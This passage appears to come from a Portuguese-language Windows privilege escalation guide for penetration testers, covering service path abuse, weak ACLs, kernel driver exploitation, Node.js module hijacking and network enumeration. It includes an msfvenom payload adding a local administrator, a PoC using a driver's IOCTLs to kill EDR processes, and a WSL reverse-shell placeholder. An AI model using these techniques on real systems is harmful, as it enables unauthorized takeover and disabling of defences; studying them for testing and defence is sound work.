	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Você pode detectar e explorar** esta vulnerabilidade com o Metasploit: `exploit/windows/local/trusted\_service\_path` Você pode criar manualmente um binário de serviço com o Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### Ações de recuperação

O Windows permite que os usuários especifiquem ações a serem executadas se um serviço falhar. Esse recurso pode ser configurado para apontar para um binário. Se esse binário puder ser substituído, talvez seja possível escalar privilégios. Mais detalhes podem ser encontrados na [documentação oficial](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## Destinos de scripts de tarefas agendadas

Para uma tarefa habilitada que execute `cmd.exe /c` com um arquivo `.bat` ou `.cmd`, verifique o script indicado nos **argumentos da ação**, assim como o `cmd.exe`. O mesmo vale para o argumento de arquivo explícito de um interpretador, como `-File` do PowerShell. Se um arquivo batch agendado contiver uma chamada literal ao PowerShell com `-File`, verifique também a ACL do script referenciado; variáveis, condicionais e encadeamento de comandos do shell exigem rastreamento manual. Um script ou diretório pai gravável pelo chamador só é uma pista de execução entre contas quando o principal configurado para a tarefa é diferente do chamador e a tarefa realmente chega a essa ação. Uma ACL que permita apenas anexar conteúdo pode ser relevante para scripts, mas um `exit` anterior ou outro fluxo de controle pode tornar as linhas anexadas inalcançáveis. Confirme as ACLs efetivas, o [contexto de execução da tarefa](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), o diretório de trabalho, o gatilho e a política de controle de aplicativos antes de afirmar que houve escalada. O inventário não deve modificar o script nem iniciar a tarefa.

## Fluxos nomeados em arquivos acessíveis

No NTFS, um arquivo legível pode ter um fluxo nomeado `:$DATA` cujo conteúdo não aparece em uma listagem comum de diretório. Para um conjunto pequeno e relevante de arquivos de backup ou configuração acessíveis, examine os **nomes e tamanhos** dos fluxos antes de abrir qualquer conteúdo; o Windows os expõe por meio de [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) e do [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item) do PowerShell. Um nome de fluxo que sugira um segredo é apenas uma pista. Verifique o acesso de leitura efetivo ao arquivo, o suporte do sistema de arquivos a fluxos, se o fluxo contém credenciais utilizáveis e a qual conta elas realmente permitem autenticação. Evite varreduras recursivas de fluxos e a exibição do conteúdo dos fluxos durante a enumeração de rotina.

## Entradas auxiliares do Windows Driver Kit agendadas

O Windows Driver Kit opcional inclui `StandaloneRunner.exe`, que pode consumir os arquivos `command.txt`, `reboot.rsf` e `working\rsf.rsf` de um projeto no diretório de execução. Uma tarefa agendada ou serviço que inicie esse auxiliar com uma conta privilegiada pode transformar o acesso de gravação de baixo privilégio a essas entradas em execução de comandos no contexto dessa conta, mesmo quando o próprio executável auxiliar estiver protegido. Confirme a existência do consumidor privilegiado e que **ambos** os arquivos auxiliares podem ser criados ou modificados; encontrar apenas o auxiliar não é suficiente.

Para uma tarefa agendada, examine o [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) da ação e as ACLs dos dois caminhos dos arquivos auxiliares. Se a tarefa não especificar um diretório de trabalho, o diretório do executável é apenas uma pista a verificar, não uma prova de onde a tarefa lê suas entradas. O requisito do arquivo de trabalho do projeto também precisa ser atendido. Verifique o principal efetivo da tarefa em vez de presumir que ela é executada como SYSTEM.

## Aplicativos

### Aplicativos instalados

Verifique as **permissões dos binários** (talvez seja possível sobrescrever um deles e escalar privilégios) e das **pastas** ([DLL Hijacking](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### Caminho de reparo do agente Windows do Checkmk

[CVE-2024-0670](https://checkmk.com/werk/16361) afeta versões antigas dos agentes Windows do Checkmk que gravavam arquivos de comando em `C:\Windows\Temp` e, quando a substituição falhava, executavam um arquivo preexistente protegido contra gravação. O fornecedor corrigiu o problema nas versões 2.1.0p40, 2.2.0p23, 2.3.0b1 e 2.4.0b1. Verifique o nível completo do patch instalado e se a operação afetada do agente pode ser executada; um rótulo que indique apenas a ramificação, como `2.1`, não permite determinar se há exposição. A enumeração pode verificar a versão, o estado do serviço e as permissões de Temp sem criar arquivos ou acionar comandos do agente.

#### Revisão do serviço SAML do ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) afetava o build 6210 e versões anteriores do ADSelfService Plus; o fornecedor corrigiu o problema no build 6211. A vulnerabilidade só é relevante se o SAML SSO **estiver ou tiver estado** habilitado. Portanto, uma entrada de produto instalado ou um caminho de serviço é uma pista, não uma confirmação de vulnerabilidade: confirme o build exato, o histórico de configuração do SAML, a acessibilidade do serviço pela rede e a conta usada para executá-lo. A execução de código por meio do serviço herda os privilégios dessa conta; para executar como SYSTEM, a instância precisa ser executada como SYSTEM. Um arquivo `OfflineBackup_*.ezip` legível no diretório Backup do produto é uma pista separada sobre um backup criptografado, não uma evidência de credenciais utilizáveis nem dessa falha no SAML. Durante a enumeração de rotina, registre o caminho e os direitos de acesso sem descompactar o arquivo.

#### Limites entre o controlador Jenkins e contas de domínio

Em um controlador Jenkins no Windows, diferencie a permissão para criar ou configurar um job da permissão para iniciá-lo: [a documentação do Jenkins apresenta essas permissões separadamente como `Job/Create`, `Job/Configure` e `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Um agendamento configurado ou um acionador remoto pode oferecer outra forma de iniciar o build, mas confirme se está habilitado e se o build realmente é executado. A execução usa a identidade do controlador ou do agente selecionado, e uma credencial armazenada só pode ser usada se o job tiver acesso ao seu escopo. Separadamente, verifique o acesso aos metadados de `JENKINS_HOME`: o Jenkins armazena material de credenciais e chaves de criptografia em `credentials.xml`, `secrets/hudson.util.Secret` e `secrets/master.key` ([armazenamento de segredos do Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). A mera presença desses arquivos não revela uma senha; verifique o **acesso de leitura aos arquivos necessários** e uma via distinta de reutilização da conta, sem imprimir segredos em saídas compartilhadas. Se essa conta tiver permissão de escrita em `scriptPath` do objeto de usuário do AD, confirme que o caminho do script permite gravação e que há um processo real de logon ou agendamento, executado como o usuário-alvo, que o consome antes de considerar isso uma execução entre usuários. Qualquer controle adicional sobre grupos exige a verificação separada dos direitos efetivos no AD.

#### Identidade do agente auto-hospedado do Azure Pipelines

Em um projeto do Azure DevOps Server ou Azure Pipelines, diferencie a permissão para **criar ou editar** um pipeline da permissão para **colocá-lo na fila** e usar o pool de agentes selecionado; a [Microsoft documenta separadamente as permissões de pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) e a [autorização do pool](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Se uma conta com menos privilégios puder enviar uma etapa de script e executar esse pipeline em um agente Windows auto-hospedado, a etapa será executada como a [conta de sistema operacional configurada para o agente](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Antes de afirmar que há uma transição entre usuários ou para SYSTEM, verifique o pipeline exato, as restrições de branch e recursos, o pool autorizado, se o job pode ser executado e a identidade do serviço do agente. Um agente instalado, uma função no projeto ou acesso de escrita ao repositório são apenas pistas; durante a enumeração passiva, revise as permissões e os metadados locais do serviço sem iniciar um build.

#### Credenciais do Microsoft Entra Connect Sync

A [Microsoft diferencia](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) a **conta de serviço ADSync**, que executa o serviço de sincronização e acessa seu banco de dados SQL, da **conta do conector do AD DS**, cujas permissões no diretório dependem dos recursos de sincronização configurados. As credenciais do conector são armazenadas criptografadas nesse banco de dados, e o material de chave é [protegido pelo DPAPI sob a conta de serviço ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). A presença de um serviço de sincronização instalado, de um grupo local com nome sugestivo de administrador ou de visibilidade do banco de dados, por si só, não comprova que seja possível descriptografar credenciais ou escalar privilégios no domínio. Verifique separadamente os direitos reais de leitura do banco de dados, o acesso à conta de serviço e às chaves, o layout da instalação e do SQL, a identidade do conector configurado e os privilégios efetivos dessa identidade no AD. A enumeração de rotina deve exibir apenas metadados do serviço e de acesso, sem consultar nem imprimir os segredos armazenados.

#### Permissões de DLLs de suporte de drivers de impressora

Um driver de impressora instalado pode manter DLLs de suporte em `C:\ProgramData` e carregá-las em um processo de impressão com mais privilégios. Verifique as ACLs do diretório exato do driver e das DLLs, incluindo os diretórios pai e os pontos de nova análise, mesmo que a enumeração de impressoras por WMI esteja bloqueada. Para o [problema no driver de impressora Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), o caminho informado era `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; a [divulgação original](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) descreve o carregamento de DLL pelo `PrintIsolationHost.exe`. Uma ACL que permita gravação é apenas uma pista: verifique o acesso efetivo de gravação após considerar entradas de negação, se o driver relevante está instalado e carrega o arquivo sob uma identidade privilegiada, e se o driver atualizado ou o programa de segurança do fornecedor corrigiu a instalação. Não conclua que há uma vulnerabilidade apenas pelo nome do diretório ou pela versão do driver.

### Permissões de gravação

Verifique se você pode modificar algum arquivo de configuração para ler um arquivo especial ou modificar algum binário que será executado por uma conta de Administrador (schedtasks).

Uma forma de encontrar permissões fracas em pastas e arquivos do sistema é fazer o seguinte:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### Persistência/execução por carregamento automático de plugins do Notepad++

O Notepad++ carrega automaticamente qualquer DLL de plugin nas subpastas `plugins`. Se houver uma instalação portátil ou cópia com permissões de gravação, adicionar um plugin malicioso permite a execução automática de código dentro de `notepad++.exe` a cada inicialização (inclusive a partir de `DllMain` e dos callbacks do plugin).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### Executar na inicialização

**Verifique se você consegue sobrescrever alguma chave do registro ou algum binário que será executado por outro usuário.**\
**Leia** a **página a seguir** para saber mais sobre **locais interessantes de autorun para escalar privilégios**:

{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### Drivers

Procure possíveis drivers de terceiros **estranhos/vulneráveis**.

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Se um driver expõe uma primitiva arbitrária de leitura/escrita no kernel (comum em handlers IOCTL mal projetados), você pode escalar privilégios roubando diretamente um token SYSTEM da memória do kernel.<sup>[[13]](#references)</sup> Veja a técnica passo a passo aqui:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Material relacionado à exploração do kernel do Windows:

Para um caso de ring buffer em modo kernel com registradores de leitura/escrita graváveis pelo usuário, veja a [variante de streaming em loop USB MIDI](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Para bugs de race condition em que a chamada vulnerável abre um caminho do Object Manager controlado pelo atacante, desacelerar deliberadamente a busca (usando componentes com comprimento máximo ou cadeias profundas de diretórios) pode ampliar a janela de microssegundos para dezenas de microssegundos:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### UAFs em filas cancel-safe, divulgações de paged pool e pivôs de I/O ring

Algumas cadeias de LPE no kernel do Windows podem ser construídas a partir de dois bugs individualmente fracos: uma **race condition no ciclo de vida de uma fila cancel-safe** que libera uma solicitação/CBD enquanto o lock da fila ainda está mantido, e uma divulgação por **liberação do lock antes da cópia** que vaza uma alocação liberada de paged pool durante `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Observações de auditoria e exploração:

- **Liberar sob lock + cancelar depois**: procure um caminho de sucesso que faça **Acquire -> CompleteRequest/free -> Release**, enquanto o caminho de cancelamento faz **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Se o caminho de sucesso chegar a `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` antes de liberar o lock da CBDQ/CSQ, uma thread bloqueada em `NtCancelIoFileEx -> IopCsqCancelRoutine` pode retomar depois e passar um `PFLT_CALLBACK_DATA` já liberado para o callback de remoção do driver.
- **Reaproveite o objeto de fila liberado** com uma alocação de paged pool do mesmo tamanho controlada pelo atacante. As entradas da fila de dados do `NPFS` são úteis porque o payload e o tamanho são controláveis, e depois podem ser sondadas com operações de leitura/consulta de pipe. Se o objeto liberado contiver links de lista, sobrescreva-os com uma **lista cíclica de nós de solicitação falsos na memória do usuário** para que o driver processe repetidamente estruturas de solicitação definidas pelo atacante, em vez de parar no cabeçalho da lista original.
- **Evolua uma escrita previsível**: se a solicitação falsa redirecionar um ponteiro de contexto aninhado usado por escritas de bookkeeping (timestamps / QPC / campos adjacentes à contagem de referências), você poderá obter uma escrita no kernel com **endereço controlado, mas valor não controlado**. Nesse caso, mire no campo **length/size** de um objeto de pool pulverizado, em vez de um ponteiro final de código/dados, e então percorra o spray até que o objeto corrompido permita uma **leitura fora dos limites em paged pool**.
- **Padrão de divulgação explorável por race condition**: qualquer syscall que faça `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` é uma forte candidata. A confiabilidade melhora quando o atacante pode aumentar o buffer copiado (por exemplo, adicionando muitas entradas de lista/recurso que aumentem o tamanho final da alocação de um serializador), pois uma cópia mais longa amplia a janela de substituição sem necessariamente travar a máquina.
- **Alvos de preenchimento com muitos ponteiros**: os arrays de buffers registrados do Windows **I/O ring** são excelentes alvos de divulgação, porque o tamanho do paged pool é controlado pelo atacante (`8 * regBufferCnt`) e cada elemento é um ponteiro do kernel para um `_IOP_MC_BUFFER_ENTRY`. Vaze um desses arrays, recupere o `IORING_OBJECT` ao redor e então corrompa **`RegBuffers`** e **`RegBuffersCount`** para que operações subsequentes do I/O ring usem entradas forjadas pelo atacante e forneçam leitura/escrita arbitrária no kernel. Se a única escrita disponível fornecer um byte estável (por exemplo, de `KUSER_SHARED_DATA+0x14`), use **escritas desalinhadas sobrepostas** para montar um ponteiro de usuário com bytes repetidos, como `0x0101010101010101`, mapeie-o com `VirtualAlloc` e coloque ali o array de buffers registrados forjado.<sup>[[30]](#references)</sup>

Indicadores úteis para depuração:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Depois de obter leitura/gravação arbitrária do kernel por meio do I/O ring corrompido, roube um token SYSTEM usando o fluxo de trabalho padrão pós-primitive:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### Primitives de corrupção de memória de Registry hive

Vulnerabilidades modernas em hive permitem organizar layouts determinísticos, abusar de descendentes graváveis de HKLM/HKU e converter corrupção de metadados em overflows de kernel paged-pool sem um driver personalizado. Aprenda a cadeia completa aqui:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### Confusão de tipos em modo direto de `RtlQueryRegistryValues` a partir de caminhos controlados pelo atacante

Alguns drivers aceitam um caminho de Registry fornecido pelo userland, validam apenas se é uma string UTF-16 válida e, em seguida, chamam `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` com `RTL_QUERY_REGISTRY_DIRECT` apontando para um escalar na stack, como `int readValue`. Se `RTL_QUERY_REGISTRY_TYPECHECK` estiver ausente, `EntryContext` é interpretado de acordo com o tipo **real** do Registry, não o tipo esperado pelo desenvolvedor.

Isso cria duas primitives úteis:<sup>[[24]](#references)[[25]](#references)</sup>

- **Deputy confused / oracle**: um caminho absoluto `\Registry\...` controlado pelo usuário permite que o driver consulte chaves escolhidas pelo atacante, revele sua existência por meio de códigos de retorno/logs e, às vezes, leia valores aos quais o chamador não teria acesso direto.
- **Corrupção de memória do kernel**: um destino escalar como `&readValue` pode sofrer confusão de tipos como `REG_QWORD`, `UNICODE_STRING` ou um buffer binário dimensionado, dependendo do tipo do valor do Registry.

Observações práticas sobre exploração:

- **Mitigação do Windows 8+**: se a consulta atingir um **hive não confiável** com `RTL_QUERY_REGISTRY_DIRECT`, mas sem `RTL_QUERY_REGISTRY_TYPECHECK`, os chamadores do kernel sofrem um crash com `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Para manter a explorabilidade, procure **chaves graváveis pelo atacante em hives confiáveis do sistema**, em vez de preparar valores sob `HKCU`.
- **Preparação em hive confiável**: use o NtObjectManager para enumerar descendentes graváveis de `\Registry\Machine` e execute novamente a verificação com um token **de baixa integridade** duplicado para encontrar chaves acessíveis a partir de contextos sandboxed:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: uma gravação direta de 8 bytes em um `int` de 4 bytes corrompe dados adjacentes da stack e pode sobrescrever parcialmente um ponteiro de callback/função próximo.
- **`REG_SZ` / `REG_EXPAND_SZ`**: o modo direto espera que `EntryContext` aponte para uma `UNICODE_STRING`. Se o código primeiro carregar um `REG_DWORD` controlado pelo atacante em um escalar da stack e depois reutilizar esse mesmo buffer para uma leitura de string, o atacante controla `Length`/`MaximumLength` e influencia parcialmente o ponteiro `Buffer`, resultando em uma gravação no kernel parcialmente controlada.
- **`REG_BINARY`**: para dados binários grandes, o modo direto trata o primeiro `LONG` em `EntryContext` como o tamanho de buffer com sinal. Se uma leitura anterior de `REG_DWORD` deixar um valor **negativo** controlado pelo atacante no escalar reutilizado, a consulta seguinte de `REG_BINARY` copia bytes do atacante diretamente sobre slots adjacentes da stack, o que costuma ser o caminho mais simples para sobrescrever completamente um ponteiro de callback.

Padrão de busca eficaz: **leituras heterogêneas do registro na mesma variável da stack sem reinicializá-la**. Procure por `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, ponteiros `EntryContext` reutilizados e caminhos de código nos quais a primeira leitura do registro controla se uma segunda leitura ocorre.

#### Abusando da ausência de FILE_DEVICE_SECURE_OPEN em objetos de dispositivo (LPE + EDR kill)

Alguns drivers de terceiros assinados criam seu objeto de dispositivo com um SDDL forte via IoCreateDeviceSecure, mas se esquecem de definir FILE_DEVICE_SECURE_OPEN em DeviceCharacteristics. Sem essa flag, a DACL segura não é aplicada quando o dispositivo é aberto por um caminho que contém um componente extra, permitindo que qualquer usuário sem privilégios obtenha um handle usando um caminho de namespace como:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\anything
- \\ .\\amsdk\\anyfile (de um caso real)

Quando um usuário consegue abrir o dispositivo, os IOCTLs privilegiados expostos pelo driver podem ser abusados para LPE e adulteração. Exemplos de recursos observados na prática:
- Retornar handles com acesso total a processos arbitrários (roubo de token / shell SYSTEM via DuplicateTokenEx/CreateProcessAsUser).
- Leitura/gravação bruta e irrestrita do disco (adulteração offline, técnicas de persistência no boot).
- Encerrar processos arbitrários, incluindo Protected Process/Light (PP/PPL), permitindo eliminar AV/EDR a partir do user land via kernel.

Padrão mínimo de PoC (user mode):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Mitigações para desenvolvedores
- Sempre defina FILE_DEVICE_SECURE_OPEN ao criar objetos de dispositivo que devem ser restritos por uma DACL.
- Valide o contexto do caller para operações privilegiadas. Adicione verificações de PP/PPL antes de permitir o encerramento de processos ou o retorno de handles.
- Restrinja os IOCTLs (máscaras de acesso, METHOD_*, validação de entrada) e considere modelos intermediados em vez de privilégios diretos do kernel.

Ideias de detecção para defensores
- Monitore aberturas em modo de usuário de nomes de dispositivo suspeitos (por exemplo, \\ .\\amsdk*) e sequências específicas de IOCTL indicativas de abuso.
- Aplique a lista de bloqueio de drivers vulneráveis da Microsoft (HVCI/WDAC/Smart App Control) e mantenha suas próprias listas de permissão/bloqueio.


## PATH DLL Hijacking

Se você tiver **permissões de escrita em uma pasta presente no PATH**, poderá conseguir fazer hijack de uma DLL carregada por um processo e **escalar privilégios**.<sup>[[2]](#references)</sup>

Verifique as permissões de todas as pastas no PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Para obter mais informações sobre como abusar dessa verificação:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## Hijacking da resolução de módulos do Node.js / Electron via `C:\node_modules`

Esta é uma variante de **Windows uncontrolled search path** que afeta aplicações **Node.js** e **Electron** quando fazem uma importação sem caminho, como `require("foo")`, e o módulo esperado está **ausente**.<sup>[[20]](#references)</sup>

O Node resolve pacotes percorrendo a árvore de diretórios para cima e verificando as pastas `node_modules` em cada diretório pai. No Windows, essa busca pode chegar à raiz da unidade, então uma aplicação iniciada de `C:\Users\Administrator\project\app.js` pode acabar verificando:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Se um **usuário com poucos privilégios** puder criar `C:\node_modules`, poderá colocar um `foo.js` malicioso (ou uma pasta de pacote) e aguardar que um **processo Node/Electron com mais privilégios** tente resolver a dependência ausente. O payload é executado no contexto de segurança do processo vítima, o que resulta em **LPE** sempre que o alvo é executado como administrador, por uma tarefa agendada elevada/um wrapper de serviço ou por uma aplicação de desktop privilegiada iniciada automaticamente.

Isso é especialmente comum quando:

- uma dependência é declarada em `optionalDependencies`<sup>[[22]](#references)</sup>
- uma biblioteca de terceiros envolve `require("foo")` em um `try/catch` e continua em caso de falha
- um pacote foi removido das builds de produção, omitido durante o empacotamento ou não foi instalado
- o `require()` vulnerável está bem fundo na árvore de dependências, em vez de estar no código principal da aplicação

### Procurando alvos vulneráveis

Use o **Procmon** para comprovar o caminho de resolução:<sup>[[23]](#references)</sup>

- Filtre por `Process Name` = executável do alvo (`node.exe`, o EXE da aplicação Electron ou o processo wrapper)
- Filtre por `Path` `contains` `node_modules`
- Concentre-se em `NAME NOT FOUND` e na última abertura bem-sucedida em `C:\node_modules`

Padrões úteis para revisão de código em arquivos `.asar` desempacotados ou no código-fonte da aplicação:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### Exploitation

1. Identifique o **nome do pacote ausente** usando o Procmon ou analisando o código-fonte.
2. Crie o diretório de busca na raiz, caso ainda não exista:

```powershell
mkdir C:\node_modules
```

3. Coloque um módulo com o nome exato esperado:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Acione o aplicativo vítima. Se o aplicativo tentar executar `require("foo")` e o módulo legítimo estiver ausente, o Node poderá carregar `C:\node_modules\foo.js`.

Exemplos reais de módulos opcionais ausentes que se encaixam nesse padrão incluem `bluebird` e `utf-8-validate`, mas a **técnica** é o que pode ser reutilizado: encontre qualquer **import bare ausente** que um processo privilegiado do Windows com Node/Electron resolverá.

### Ideias de detecção e hardening

- Gere um alerta quando um usuário criar `C:\node_modules` ou gravar novos arquivos/pacotes `.js` nesse diretório.
- Procure processos de alta integridade lendo de `C:\node_modules\*`.
- Inclua todas as dependências de runtime na produção e audite o uso de `optionalDependencies`.
- Revise o código de terceiros em busca de padrões silenciosos como `try { require("...") } catch {}`.
- Desative sondagens opcionais quando a biblioteca oferecer suporte (por exemplo, algumas implantações de `ws` podem evitar a sondagem legada de `utf-8-validate` com `WS_NO_UTF_8_VALIDATE=1`).

## Rede

### Compartilhamentos

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### arquivo hosts

Verifique se há outros computadores conhecidos codificados no arquivo hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### Interfaces de Rede e DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### Portas abertas

Verifique se há **serviços restritos** acessíveis externamente

```bash
netstat -ano #Opened ports?
```

Para um listener local, correlacione o PID com o proprietário do processo, o caminho do executável e qualquer serviço ou tarefa agendada que o inicie. Um serviço de controle remoto pode conceder acesso como o usuário da sessão interativa somente se os controles de autenticação e de comandos permitirem. Um aplicativo TCP personalizado executado com uma conta de privilégios mais elevados é um alvo de análise separado: o listener e o caminho do binário são pistas passivas, enquanto uma via autenticada de corrupção de memória exige a análise desse binário específico e das entradas que ele pode receber. Se uma porta exposta parecer pertencer a um processo do sistema, compare-a com [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) antes de atribuir o serviço de backend; uma regra de encaminhamento, por si só, não comprova que o destino esteja acessível ou vulnerável.

### Tabela de roteamento

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### Tabela ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### Regras de Firewall

[**Confira esta página para ver comandos relacionados ao Firewall**](../basic-cmd-for-pentesters.md#firewall) **(listar regras, criar regras, desativar, desativar...)**

Mais[ comandos para enumeração de rede aqui](../basic-cmd-for-pentesters.md#network)

### Windows Subsystem for Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

O binário `bash.exe` também pode ser encontrado em `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Se você obtiver acesso como usuário root, poderá escutar em qualquer porta (na primeira vez que usar `nc.exe` para escutar em uma porta, uma janela gráfica perguntará se o `nc` deve ser permitido pelo firewall).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Para iniciar o bash facilmente como root, você pode usar `--default-user root`

Você pode explorar o sistema de arquivos do `WSL` na pasta `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

